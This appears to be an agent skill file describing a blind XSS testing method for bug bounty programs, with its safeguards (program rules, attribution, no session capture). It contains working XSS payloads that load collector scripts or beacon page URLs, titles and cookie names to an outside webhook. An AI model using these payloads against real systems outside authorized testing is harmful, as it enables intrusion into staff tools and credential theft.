---
name: blind-xss
description: "Use when stored input renders where you can't see it (support, moderation, staff tools): blind XSS."
---

# Blind XSS

Blind XSS is stored XSS whose render point you neither own nor can see. The
proof arrives later and elsewhere, you write the payload without knowing the
render context, the people who run it aren't yours, the lifecycle runs for days
past the end of the run, and the evidence has to bind a later fire back to an
earlier submission. None of the owned-render-point loop in `stored-xss` applies.

**Load with:** `xss`. Load it now, before your first payload; it's the shared
core and owns pressure states and status rules. Also load `live-testing-policy`,
`general-security-testing-policy` and `attempt-recording-policy`;
`account-testing-policy` when the submission needs an owned account;
`public-forums` when the artifact is publicly visible. `program-testing-policy`
decides scope, rate and per-program staff-testing prohibitions, and nothing here
overrides one. Otherwise `live-testing-policy` allows staff-facing tests; ask
first if one opens a real support ticket or sales lead.

## Blind XSS here

**When it applies.** The trigger is a property of the **consumer**, not the
response:

- a form whose stated purpose is to be read by staff: support, contact, abuse,
  DMCA, appeal, refund, bug report, feedback, verification,
  partner/creator/grant application, careers
- a survey, feedback widget, NPS prompt or research questionnaire: the consumer
  is an analytics dashboard, a BI tool or a researcher's export, and the
  thank-you page says nothing about the render context; treat it as blind unless
  a review step or confirmation email echoes the value back
- a moderation or review pipeline: report-a-user, report-content, marketplace or
  app submission
- a value that lands in operational tooling: request headers (`User-Agent`,
  `Referer`, `X-Forwarded-For`) into a log viewer, a crafted error into an
  exception dashboard, a filename into an ops console
- any stored field whose enumerated render points you can't fully account for

It also applies when a lane is about to be closed as inert: if you only watched
the originating page, blind is the untested channel, not a conclusion.

**Control questions** (`xss` *Control first*, applied here). You get one best
payload per surface, so think before you send:

- The staff view you can't see is its own renderer (helpdesk, CRM, moderation or
  log tool). Which fields does it show, and which might it leave unescaped?
  Hence every field, not just the body.
- Where else does the submission go: a confirmation email, an export, a
  notification, another admin view? Each is a separate render.
- What did the acceptance probe show about validation, caps and any named
  sanitizer? Does the API skip a check the web form applies? Use the answers to
  place the payload, not to send more.

## You see → read

| You see | Read |
| --- | --- |
| The staff consumer may be out of scope, staff testing may be prohibited, or the intake never mounts | [`consumer-reach.md`](../xss/references/consumer-reach.md); `program-testing-policy` decides the program's rules |
| The acceptance probe shows a sanitizer or renderer library (DOMPurify and the like) on the intake | [`technique-packs/sanitizer-library.md`](../xss/references/technique-packs/sanitizer-library.md); pin its version before testing it |
| The payload draws a 403 or challenge that the inert acceptance probe didn't | `waf-live-policy` to classify it; with a reproducible differential, `waf` plus [`waf-evasion.md`](../xss/references/waf-evasion.md), worked out on an owned, observable surface, never through the staff queue. The one-payload cap still binds. |
| The same submission may also show up in an export, email, notification, or another view | [`lifecycle.md`](../xss/references/lifecycle.md), which owns later-consumer discovery; don't restate it here |
| A correlated fire names a staff origin, and you need to know what script there is worth | `trust-map` for that domain, then the tiers in [`xss-value.md`](../xss/references/xss-value.md) |
| A correlated fire is `Confirmed` | `impact-escalation`, which routes to `xss-escalation`; the evidence-tier and blast-radius rules here still apply |

## Next

**Lane changed?** You can see the render point as an owned viewer →
`stored-xss`; the value comes back in the same response → `reflected-xss`; it
reaches a sink through client-side JS you can read and run → `dom-xss`. The
shared core stays in `xss`.

## Collector contract

Resolve the callback base from **`BBH_XSS_CALLBACK_BASE`**. Never hardcode a
per-researcher URL or webhook into this skill: agents run on other hosts and the
identifier is researcher-specific. A Discord webhook URL is a bearer credential
and lives only in environment configuration, never in shared text.

- **Primary:** an XSS.report-style hosted callback (the env var holds the
  `https://xss.report/c/<handle>` base).
- **Fallback:** a Discord webhook, used when the program prohibits third-party
  callback infrastructure for blind findings (often worded "do not use
  third-party callbacks for blind/OOB vulnerabilities"). It's also the
  minimal-capture instrument: it sends only what the payload explicitly writes,
  with no automatic cookie, storage or DOM collection.

## Payload contract: exactly two

One payload per distinct surface, so a fire identifies its source. Put it in
**every** field of a submission a reviewer reads, not only the message body:
name, subject, company, URL, order reference, attachment filename. The body is
usually the one field someone escaped.

**Primary: hosted collector, external script.** Works where the collector origin
passes `script-src`; collector-served logic survives truncation and can be
updated after planting.

```text
"><script src=BBH_XSS_CALLBACK_BASE></script>
```

**Fallback: Discord webhook, inline beacon.** The webhook serves no JavaScript
and needs a POST, so the payload sends the request itself. Fetch is the main
fallback transport and delivers both evidence tiers; the image variant sends a
GET instead of the JSON POST, so it only works if the collector keeps that
request. Use fetch when `connect-src` allows it and the image variant when only
`img-src` does; either can carry an execution signal under a CSP that blocks the
other.

```text
"><script>var c=document.cookie.split(';').map(x=>x.trim().split('=')[0]).filter(Boolean).join(',');fetch('WEBHOOK_URL',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({content:'FIRE <program>-<surface>-<field>-<runid> | '+location.href+' | '+document.title+' | cookies: '+c})})</script>
"><img src onerror="new Image().src='WEBHOOK_URL?probe='+encodeURIComponent('FIRE <program>-<surface>-<field>-<runid> | '+location.href)">
```

Fetch can deliver Tier 1 (token, `location.href`, `document.title`) and Tier 2
(cookie **names only**); the image variant carries only the token and runtime
URL. Its `probe=` GET can support `Confirmed` **if** the collector retains the
full request with the planted token, runtime `location.href` (origin and page)
and timestamp, joined to the accepted submission: it's Tier 1 only when its full
GET is retained and correlated. A bare GET, truncated URL or uncorrelated hit is
only a connection clue; keep `Pending-OOB` until execution-specific evidence
exists. Do not automatically resubmit to a staff queue to turn a weak signal
into a finding. The variants cover different CSP paths; they're no license to
iterate.

## Evidence tiers

- **Tier 1, execution proof:** token, executing origin and path, page
  identifier. This is the basis of "the support form is vulnerable to XSS."
- **Tier 2, extractability:** auth cookie **names and flags only** (non-HttpOnly
  status). It proves JS in the privileged context can read credential material
  without exfiltrating a single live session value: "JS execution confirmed;
  non-HttpOnly auth cookies readable by name" is as valid for impact as a report
  holding the value.

Session values never leave the staff browser unless the program's own rules
explicitly permit full session capture; if one does, that's a deliberate
per-program decision to record, not a default. Default hosted collectors capture
cookies, storage and DOM automatically and can't be configured down, so treat a
fire from the primary collector accordingly and put only Tier 1 plus recorded
extractability facts in the report.

## Correlation: an uncorrelated callback is not evidence

A blind fire arrives hours or weeks later, out of session, with no request
context. Without provenance in the payload it only proves that *someone's*
payload ran somewhere, which can't be written up.

Bind correlation **into the payload itself** (the
`FIRE <program>-<surface>-<field>-<runid>` token in the beacon, or the
collector's per-payload label), not only into local notes, and record the same
token in the Attempts entry at submission. A fire is reportable only when it
joins to a submission record on that token. On fire, capture at least the token,
`location.href`, `document.title` or another page identifier, and a timestamp;
that establishes *where* it ran, which is what the report needs.

## Disclosure prose

Put this plain-prose notice in the submission body, in a different field from
the payload (a sanitizer that strips the payload can take its formatting too):

> Hey <program>, this is an authorized security probe by researcher <handle> as
> part of <program>'s bug bounty program, <date>. No action is needed; the
> ticket can be disregarded and closed. Thank you and have a good day.

It's written for the support agent: they see it, disregard it, and close the
ticket instead of filing an IR ticket. Don't write "do not open this": the
mechanism needs a staff member to open the ticket in some view, and closing
still means opening. On a survey there's no ticket; say the response can be
disregarded, in a free-text answer other than the one carrying the payload. The
disclosure is for the *human* and the correlation token for the *record*;
neither unlocks a program that prohibits staff-facing testing.

## Acceptance probe before payload

You can't verify storage, but you can usually verify acceptance: a `200`, a
ticket or case ID, a confirmation email. Send an inert marked submission first
to learn field caps, validation, and whether the intake reaches a human at all.
A payload into a form that silently drops submissions leaves a permanent,
unexplained negative.

## Blast radius: the risks that actually govern

Name the risk and bound the action; don't gate on importance.

- **Workflow disruption.** Rewriting the DOM, redirecting, opening dialogs or
  breaking the ticket UI obstructs real support work for real users. Keep the
  effect to a silent beacon: no `alert`, no navigation, no DOM mutation.
- **Attribution.** An unattributed script firing in an admin console looks
  exactly like a live intrusion. Send the program's attribution header
  (`X-Bug-Bounty: <handle>`) where supported, plus the disclosure prose.
- **Residue.** These submissions land in a production queue and stay there.
  Record the ticket or case ID and the withdrawal or closure path at submission
  time. No withdrawal mechanism is a fact to record, not a reason to skip, but
  it raises the bar on keeping the payload silent.
- **Volume.** One best payload per surface, sent once or at most twice (the
  acceptance probe counts). Iterating families through a staff queue is spam.

## Deferred lifecycle

A blind payload doesn't resolve inside the run:

- A planted, correlated payload awaiting an external channel is pressure state
  **`pending`** (owned by the `xss` core). `pending` is not `cold` and must not
  trigger the automatic pivot; work other hypotheses without retiring the lane.
- Status on planting is **`Pending-OOB`** (the `xss` core's status rules). A
  correlated fire from the planted executable payload with origin and page
  evidence becomes `Confirmed`, including a fully evidenced image callback as
  above. A bare collector hit remains `Pending-OOB`.
- Register every planted payload in the retest queue with its correlation token,
  so a fire weeks later reaches a future agent.
- End-of-run reporting lists planted-and-pending payloads with surfaces and
  tokens. A run that planted six canaries and reported "no XSS found" has
  misreported its own state.

## Evidence standard

- **Submission side:** URL and method, field, exact payload variant, correlation
  token, acceptance response, ticket or case ID, auth state, timestamp, and
  whether the disclosure prose was included.
- **Fire side:** token, executing origin and path, page identifier, delay,
  cookie names if Tier 2 fired, viewer role if inferable.

The report is the join of the two; neither half alone is a finding.
